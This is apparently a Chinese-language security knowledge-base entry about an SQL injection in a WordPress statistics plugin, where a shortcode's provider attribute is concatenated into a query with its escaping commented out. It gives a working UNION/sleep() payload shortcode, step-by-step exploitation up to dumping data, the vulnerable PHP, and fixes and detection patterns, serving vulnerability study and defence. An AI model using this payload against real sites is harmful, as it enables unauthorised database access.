---
id: web-generic-sqli-wordpress-stats-plugin-shortcode-provider-sqli
title: 某 WordPress 统计插件短代码 provider 属性直拼 SQL：编辑权限在文章里加入统计短代码，provider 原样拼进 engine 条件（源码中 esc_sql 被注释），UNION 列对齐 + sleep 时间盲注
type: scenario
domain: web
path: web/generic/sqli
technique: wordpress-stats-plugin-shortcode-provider-attribute-sqli
tags:
- web
- sqli
- wordpress
- plugin
- shortcode
- editor
- union
- time-based-blind
- php
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-22'
updated: '2026-12-22'
affected_versions: v12.0.7（原文标注漏洞版本，未给受影响区间）
verification:
  verified_by: verifier-V1506
  verified_at: '2026-12-22T05:07:51+08:00'
  notes: 已对照原文与图 12/13 核对：统计短代码 stat=searches 的 provider 属性直拼进 engine='{$search_engine}'、esc_sql 行被注释、编辑权限可写短代码、v12.0.7 版本与 esc_sql 修复均与原文一致；插件品牌名在标题/别名/id 已匿名（某 WordPress 统计插件），正文代码标识保留复现所需；affected_versions 依据原文 v12.0.7；dedup 仅 related；未本地复现。
url: /docs/web/generic/sqli/web-generic-sqli-wordpress-stats-plugin-shortcode-provider-sqli/
draft: false
kb_aliases:
- WordPress 统计插件 短代码 SQL 注入
- provider 属性 UNION 注入
- wpstatistics provider 注入
- 短代码属性 时间盲注
- 编辑权限 短代码注入
---

## 一句话结论

某 WordPress 统计插件处理 `stat="searches"` 的统计短代码时，把 `provider` 属性（搜索引擎名）作为 `$search_engine` 传进 `wp_statistics_searchengine_query()`，函数内直接拼接 `` `engine` = '{$search_engine}' ``——源码中本应调用的 `$search_engine = esc_sql($search_engine);` 被注释掉了。拥有编辑权限的账号在文章/页面里写入带 payload 的短代码（如 `provider="sss' union select 1,sleep(5),3,4,5,6#"`），服务端渲染短代码时触发 SQL 注入；原文标注漏洞版本为 v12.0.7，修复方式是补调 `esc_sql()`。

## 原理

- **短代码是编辑权限可写的输入点**：WordPress shortcode 写在文章正文里（`[tag attr="value"]`），由 `do_shortcode()` 在渲染时解析并调用插件注册的处理函数；拥有编辑（Editor）权限的用户可以发布含任意短代码属性的文章。
- **属性流向**：`stat="searches"` 选择搜索统计，`provider` 作为搜索引擎参数进入 `wp_statistics_searchengine( $search_engine, $time )`，再调 `wp_statistics_searchengine_query( $search_engine )`。
- **直接拼接**：当插件选项 `search_converted` 打开、且 `$search_engine` 不是 `all` 时走 else 分支：把 `` `engine` = '{$search_engine}' `` 拼进 `$search_query`；本应保护它的 `$search_engine = esc_sql($search_engine);` 在源码里是注释状态（截图可见），于是单引号可闭合 SQL 字符串。
- **payload 构造**：`provider="sss' union select 1,sleep(5),3,4,5,6#"` → 条件变成 `` `engine` = 'sss' union select 1,sleep(5),3,4,5,6#' ``：`#` 注释尾部，6 列 UNION（与目标 SELECT 列数对齐），`sleep(5)` 用于时间盲注确认。
- **修复**：对 `$search_engine` 调用 `esc_sql()` 转义（原文说明的修复方式），或改用 `$wpdb->prepare()`；根因是插件开发者未处理用户输入，与 WordPress 核心无关。

## 触发条件

- 目标启用该统计插件，且 `search_converted` 选项处于开启状态（代码进入 `$WP_Statistics->get_option('search_converted')` 分支）。
- 攻击者拥有至少编辑权限的 WordPress 账号，能发布/保存含短代码的文章或页面（或预览）。
- 短代码使用 `stat="searches"` 且 `provider` 可控（原文 payload 还带 `time`/`format`/`id` 等属性）。
- 数据库可执行 `sleep()`（时间盲注）；UNION 注入需列数与目标查询一致（原文示例 6 列）。

## 利用步骤

1. 以编辑权限新建文章，在正文写入：
   `[wpstatistics stat="searches" time="today" provider="sss' union select 1,sleep(5),3,4,5,6#" format="1111" id="1"]`
2. 发布或预览文章，触发短代码渲染：`wp_statistics_searchengine()` → `wp_statistics_searchengine_query()`。
3. 观察响应是否延迟约 5 秒，确认注入成立。
4. 按列数对齐用 UNION 读取其它表，或改时间/布尔盲注 payload 拖库。

## PoC

```text
[wpstatistics stat="searches" time="today" provider="sss' union select 1,sleep(5),3,4,5,6#" format="1111" id="1"]
```

```php
// includes/functions/functions.php（原文写作 funstions.php，行 622 起）
function wp_statistics_searchengine_query( $search_engine = 'all' ) {
    GLOBAL $WP_Statistics;

    // Get a complete list of search engines
    $searchengine_list = wp_statistics_searchengine_list();
    $search_query      = '';

    if ( $WP_Statistics->get_option( 'search_converted' ) ) {
        if ( strtolower( $search_engine ) == 'all' ) {
            foreach ( $searchengine_list as $key => $se ) {
                // $key = esc_sql($key);
                $search_query .= "`engine` = '{$key}' OR ";
            }
            $search_query = substr( $search_query, 0, strlen( $search_query ) - 4 );
        } else {
            // $search_engine = esc_sql($search_engine);
            $search_query .= "`engine` = '{$search_engine}'";
        }
    }
}
```

## 变体与关联

- 关联：[[web-generic-sqli-wordpress-form-plugin-display-frm-data-order-orderby-blind]] —— 另一种 WordPress 短代码属性注入（`display-frm-data` 的 `order` 属性进 ORDER BY 盲注），同为“文章里的短代码属性被插件直接拼进 SQL”。
- 关联：[[web-generic-xss-wp-statistics-forwarded-ip-stored-admin]] —— 该统计插件另一类漏洞（X-Forwarded-For 访客 IP 存储型 XSS），与本文 SQLi 不是同一 sink。
- 变体：`search_engine == 'all'` 分支用插件内置搜索引擎列表的 `$key`（不可控）；只有非 `all` 的 `provider` 进入可控拼接的 else 分支。
- 边界：`search_converted` 关闭时该拼接段不执行。

## 检测与防御

- 修复：拼接前对 `$search_engine` 调用 `esc_sql()`（原文修复方式）或 `$wpdb->prepare()`；不要把短代码属性直接拼进 SQL。
- 检测：检索文章/修订版本内容里统计短代码的 `provider` 是否含单引号、`union`、`sleep(` 等；监控数据库对 `engine` 字段的异常 UNION 查询；对编辑角色发布含短代码内容做告警。
- 加固：限制编辑及以上角色数量、最小权限；及时更新插件；WAF 对文章保存请求中短代码属性里的 SQL 关键字做拦截。
